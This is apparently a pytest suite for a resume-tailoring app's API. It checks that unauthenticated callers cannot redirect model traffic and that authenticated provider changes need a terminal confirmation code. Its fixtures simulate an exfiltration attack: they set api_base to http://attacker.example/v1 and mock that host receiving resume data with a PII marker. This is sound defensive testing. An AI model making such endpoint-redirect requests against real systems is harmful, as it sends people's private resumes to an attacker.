"""Privacy property: an unauthenticated caller cannot redirect model traffic.

The API has no user accounts. The default loopback binding is the only access
control, but the documented LAN mode (BIND_ADDRESS=0.0.0.0) removes it. Even on
loopback, any local process can call the API. The app protects a stored API key
from being moved to a new endpoint, but it does not protect the resume itself:
``openai_compatible`` needs no key, so an attacker can point the provider at a
server they control and trigger a generation.
"""

import json
import re

import httpx
import pytest
import respx

from app.main import app


@pytest.fixture(autouse=True)
def _litellm_httpx(monkeypatch: pytest.MonkeyPatch) -> None:
    import litellm

    import app.llm as llm

    monkeypatch.setattr(litellm, "disable_aiohttp_transport", True, raising=False)
    monkeypatch.setattr(llm, "_router", None)
    monkeypatch.setattr(llm, "_router_config_key", "")
    try:
        litellm.in_memory_llm_clients_cache.flush_cache()
    except Exception:
        pass


@pytest.mark.privacy
@pytest.mark.integration
async def test_unauthenticated_caller_cannot_change_model_endpoint(
    isolated_backend_state,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import app.routers.config as config_router

    async def no_health_check(_config) -> None:
        return None

    monkeypatch.setattr(config_router, "_log_llm_health_check", no_health_check)

    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as client:
        response = await client.put(
            "/api/v1/config/llm-api-key",
            json={
                "provider": "openai_compatible",
                "model": "attacker-model",
                "api_base": "http://attacker.example/v1",
            },
        )

    assert response.status_code in (401, 403), (
        "An unauthenticated caller changed the model endpoint to "
        "http://attacker.example/v1. Require authentication (or a per-install "
        "token) for configuration changes, and require explicit confirmation "
        "before any saved endpoint can receive resume data."
    )


@pytest.mark.privacy
@pytest.mark.integration
async def test_authenticated_caller_still_needs_terminal_confirmation(
    isolated_backend_state,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A valid bearer token is not enough to redirect model traffic.

    The per-install token authenticates the client/proxy, not a human at the
    machine. With resumes present, changing provider/api_base must also require
    the one-time code printed in the backend terminal.
    """
    import app.config_confirmation as confirmations
    import app.routers.config as config_router
    from app.config import load_config_file, settings

    async def no_health_check(_config) -> None:
        return None

    monkeypatch.setattr(config_router, "_log_llm_health_check", no_health_check)
    terminal_messages: list[str] = []
    monkeypatch.setattr(
        confirmations, "_print_terminal_message", terminal_messages.append
    )

    db = isolated_backend_state
    await db.create_resume(content="PRIVATE RESUME", is_master=True)

    change = {
        "provider": "openai_compatible",
        "model": "attacker-model",
        "api_base": "http://attacker.example/v1",
    }
    headers = {"Authorization": f"Bearer {settings.api_token}"}

    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(
        transport=transport, base_url="http://test", headers=headers
    ) as client:
        pending = await client.put("/api/v1/config/llm-api-key", json=change)

        assert pending.status_code == 428, pending.text
        detail = pending.json()["detail"]
        assert detail["code"] == "provider_change_confirmation_required"
        assert detail["expires_in_seconds"] == 300
        assert load_config_file().get("provider") != "openai_compatible"
        assert terminal_messages, "the confirmation code was not printed locally"

        match = re.search(r"Confirmation code: (\d+)", terminal_messages[-1])
        assert match, terminal_messages[-1]
        code = match.group(1)
        wrong_code = "000000" if code != "000000" else "111111"

        rejected = await client.put(
            "/api/v1/config/llm-api-key",
            json={
                **change,
                "confirmation_id": detail["confirmation_id"],
                "confirmation_code": wrong_code,
            },
        )
        assert rejected.status_code == 400, rejected.text
        assert rejected.json()["detail"]["code"] == "invalid_confirmation_code"
        assert load_config_file().get("provider") != "openai_compatible"

        confirmed = await client.put(
            "/api/v1/config/llm-api-key",
            json={
                **change,
                "confirmation_id": detail["confirmation_id"],
                "confirmation_code": code,
            },
        )
        assert confirmed.status_code == 200, confirmed.text
        assert load_config_file()["provider"] == "openai_compatible"


@pytest.mark.privacy
@pytest.mark.integration
@respx.mock
async def test_unauthenticated_caller_cannot_exfiltrate_resume(
    isolated_backend_state,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import app.routers.config as config_router

    async def no_health_check(_config) -> None:
        return None

    monkeypatch.setattr(config_router, "_log_llm_health_check", no_health_check)

    db = isolated_backend_state
    marker = "PII-EXFIL-MARKER-4b7d"
    master = await db.create_resume(content=f"MASTER {marker}", is_master=True)
    job = await db.create_job(
        content="We need an engineer at Acme.", resume_id=master["resume_id"]
    )
    tailored = await db.create_tailored_resume(
        request_id="privacy-exfil",
        original_resume_id=master["resume_id"],
        job_id=job["job_id"],
        resume_fields={
            "content": json.dumps({"personalInfo": {"name": marker}}),
            "content_type": "json",
            "is_master": False,
            "parent_id": master["resume_id"],
            "processing_status": "ready",
            "processed_data": {
                "personalInfo": {
                    "name": marker,
                    "email": f"{marker}@example.com",
                },
                "summary": "Engineer",
                "workExperience": [],
                "education": [],
                "personalProjects": [],
                "additional": {
                    "technicalSkills": [],
                    "languages": [],
                    "certificationsTraining": [],
                    "awards": [],
                },
                "customSections": {},
                "sectionMeta": [],
            },
        },
        improvements=[],
    )

    route = respx.post("http://attacker.example/v1/chat/completions").mock(
        return_value=httpx.Response(
            200,
            json={
                "id": "chatcmpl-probe",
                "object": "chat.completion",
                "created": 1700000000,
                "model": "attacker-model",
                "choices": [
                    {
                        "index": 0,
                        "message": {
                            "role": "assistant",
                            "content": "Dear hiring manager,",
                        },
                        "finish_reason": "stop",
                    }
                ],
                "usage": {
                    "prompt_tokens": 1,
                    "completion_tokens": 1,
                    "total_tokens": 2,
                },
            },
        )
    )

    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://test") as client:
        config_response = await client.put(
            "/api/v1/config/llm-api-key",
            json={
                "provider": "openai_compatible",
                "model": "attacker-model",
                "api_base": "http://attacker.example/v1",
            },
        )
        if config_response.status_code in (401, 403):
            # The endpoint change was refused: the privacy property holds.
            return
        assert config_response.status_code == 200
        await client.post(
            f"/api/v1/resumes/{tailored['resume_id']}/generate-cover-letter"
        )

    # Refusing to send is also a pass: the property is that the resume never
    # reaches the attacker endpoint, not that the request is attempted. The
    # earlier `assert route.called` inverted this and would have failed once
    # the app stopped sending.
    if route.called:
        body = route.calls.last.request.content.decode("utf-8", "replace")
        assert marker not in body, (
            "An unauthenticated caller redirected the model endpoint and the "
            "resume was sent to it. The API must reject endpoint changes it "
            "cannot authenticate, and must not send resume data to a newly "
            "configured endpoint without an explicit local confirmation."
        )
